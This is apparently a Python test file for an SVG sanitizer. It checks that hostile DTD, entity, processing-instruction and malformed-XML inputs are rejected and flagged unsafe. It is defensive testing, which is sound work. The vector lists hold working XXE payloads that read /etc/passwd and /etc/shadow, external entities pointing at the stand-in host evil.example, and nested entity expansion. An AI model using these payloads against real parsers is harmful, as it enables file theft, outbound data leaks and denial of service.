"""DTD, entity, processing-instruction, and XML declaration attack tests."""
from __future__ import annotations

import unittest

from pysvgcage import SvgCageError, audit_svg, parse_svg, sanitize_svg
from pysvgcage.errors import SVGCAGE_ERROR_CODES as ERROR
from helpers import add_generated_tests


DTD_VECTORS = [
    '<!DOCTYPE svg><svg/>',
    '<!doctype svg><svg/>',
    ' <!DOCTYPE svg><svg/>',
    '\n<!DOCTYPE svg><svg/>',
    '<!DOCTYPE svg SYSTEM "http://evil.example/a.dtd"><svg/>',
    '<!DOCTYPE svg PUBLIC "-//X//EN" "http://evil.example/a.dtd"><svg/>',
    '<!DOCTYPE svg [<!ENTITY xxe SYSTEM "file:///etc/passwd">]><svg>&xxe;</svg>',
    '<!DOCTYPE svg [<!ENTITY xxe SYSTEM "file:///etc/shadow">]><svg>&xxe;</svg>',
    '<!DOCTYPE svg [<!ENTITY xxe SYSTEM "http://evil.example/x">]><svg>&xxe;</svg>',
    '<!DOCTYPE svg [<!ENTITY x "expanded">]><svg>&x;</svg>',
    '<!DOCTYPE svg [<!ENTITY a "x"><!ENTITY b "&a;&a;"><!ENTITY c "&b;&b;">]><svg>&c;</svg>',
    '<!DOCTYPE svg [<!ENTITY % p SYSTEM "http://evil.example/p">%p;]><svg/>',
    '<!DOCTYPE svg [<!ENTITY % a "<!ENTITY b \'x\'>">%a;]><svg>&b;</svg>',
    '<!DOCTYPE svg [<!ELEMENT svg ANY>]><svg/>',
    '<!DOCTYPE svg [<!ATTLIST svg onload CDATA #IMPLIED>]><svg/>',
    '<!DOCTYPE svg [<!NOTATION n SYSTEM "x">]><svg/>',
    '<!ELEMENT svg ANY><svg/>',
    '<!ATTLIST svg onload CDATA #IMPLIED><svg/>',
    '<!ENTITY x "x"><svg/>',
    '<!NOTATION n SYSTEM "x"><svg/>',
    '<svg><!DOCTYPE svg></svg>',
    '<svg><!ENTITY x "x"></svg>',
    '<svg><!ELEMENT svg ANY></svg>',
    '<!DOCTYPE svg [<!ENTITY xxe SYSTEM "file:///dev/zero">]><svg>&xxe;</svg>',
    '<!DOCTYPE svg [<!ENTITY xxe SYSTEM "file:///dev/random">]><svg>&xxe;</svg>',
]

PI_VECTORS = [
    '<?xml-stylesheet href="http://evil.example/x.css"?><svg/>',
    '<?xml-stylesheet type="text/css" href="data:text/css,body{}"?><svg/>',
    '<?xml-stylesheet href="#x"?><svg/>',
    '<?php echo 1; ?><svg/>',
    '<?pi data?><svg/>',
    '<?xml version="1.1"?><svg/>',
    '<?xml encoding="UTF-8" version="1.0"?><svg/>',
    '<?xml version="2.0"?><svg/>',
    '<?xml version="1.0" encoding="UTF-16"?><svg/>',
    '<?xml version="1.0" standalone="maybe"?><svg/>',
    '<?xml version="1.0" unexpected="x"?><svg/>',
    '<svg><?xml-stylesheet href="x"?></svg>',
    '<svg><?pi data?></svg>',
    ' <?pi data?><svg/>',
    '<?xml version="1.0"?><svg/><?pi data?>',
]

INVALID_XML_VECTORS = [
    "<svg>\x01</svg>",
    "<svg>\x08</svg>",
    "<svg>\x0b</svg>",
    "<svg>\x0c</svg>",
    "<svg>\x0e</svg>",
    "<svg>\x1f</svg>",
    "<svg>\x02</svg>",
    "<svg>\ufffe</svg>",
    "<svg>\uffff</svg>",
    "<svg>\ud800</svg>",
    "<svg>\udfff</svg>",
    "<svg>&#x0;</svg>",
    "<svg>&#x1;</svg>",
    "<svg>&#x8;</svg>",
    "<svg>&#xD801;</svg>",
    "<svg>&#xFFFE;</svg>",
    "<svg>&nbsp;</svg>",
    "<svg>&copy;</svg>",
    "<svg>&NewLine;</svg>",
    "<svg>&#x1100000;</svg>",
]


class GeneratedDtdTests(unittest.TestCase):
    pass


def _dtd_body(self, payload):
    with self.assertRaises(SvgCageError) as caught:
        parse_svg(payload)
    self.assertIn(
        caught.exception.code,
        {
            ERROR["DOCTYPE_FORBIDDEN"],
            ERROR["ENTITY_FORBIDDEN"],
            ERROR["ELEMENT_DECLARATION_FORBIDDEN"],
            ERROR["ATTLIST_FORBIDDEN"],
            ERROR["NOTATION_FORBIDDEN"],
            ERROR["MALFORMED_XML"],
        },
    )
    self.assertFalse(audit_svg(payload).safe)


add_generated_tests(GeneratedDtdTests, "dtd", DTD_VECTORS, _dtd_body)


class GeneratedPiTests(unittest.TestCase):
    pass


def _pi_body(self, payload):
    with self.assertRaises(SvgCageError) as caught:
        parse_svg(payload)
    self.assertIn(caught.exception.code, {ERROR["PROCESSING_INSTRUCTION_FORBIDDEN"], ERROR["XML_DECLARATION_INVALID"], ERROR["MALFORMED_XML"]})
    report = audit_svg(payload)
    self.assertFalse(report.safe)
    self.assertTrue(report.findings[0].code.startswith("PYSVGCAGE_"))


add_generated_tests(GeneratedPiTests, "processing_instruction", PI_VECTORS, _pi_body)


class GeneratedInvalidXmlTests(unittest.TestCase):
    pass


def _invalid_body(self, payload):
    with self.assertRaises(SvgCageError) as caught:
        parse_svg(payload)
    self.assertIn(
        caught.exception.code,
        {ERROR["INVALID_XML_CHAR"], ERROR["ILLEGAL_CHAR_REF"], ERROR["UNKNOWN_ENTITY"]},
    )
    self.assertNotIsInstance(caught.exception, UnicodeEncodeError)
    self.assertFalse(audit_svg(payload).safe)


add_generated_tests(GeneratedInvalidXmlTests, "invalid_xml", INVALID_XML_VECTORS, _invalid_body)


if __name__ == "__main__":
    unittest.main()
